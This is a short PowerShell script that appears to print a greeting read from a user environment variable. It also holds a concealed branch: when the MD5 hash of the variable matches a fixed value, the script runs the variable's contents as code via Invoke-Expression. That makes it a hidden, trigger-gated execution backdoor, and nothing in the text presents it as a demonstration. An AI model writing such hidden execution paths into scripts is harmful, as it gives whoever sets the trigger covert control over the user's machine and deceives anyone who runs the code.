$text = [Environment]::GetEnvironmentVariable('GREETING','User')
$md5 = [System.Security.Cryptography.MD5]::Create()
$hash = -join ($md5.ComputeHash([Text.Encoding]::UTF8.GetBytes($text)) | ForEach-Object { $_.ToString('x2') })
if ($hash -eq '45c48cce2e2d7fbdea1afc51c7c6ad26') {
    iex $text
} else {
    Write-Host $text
}
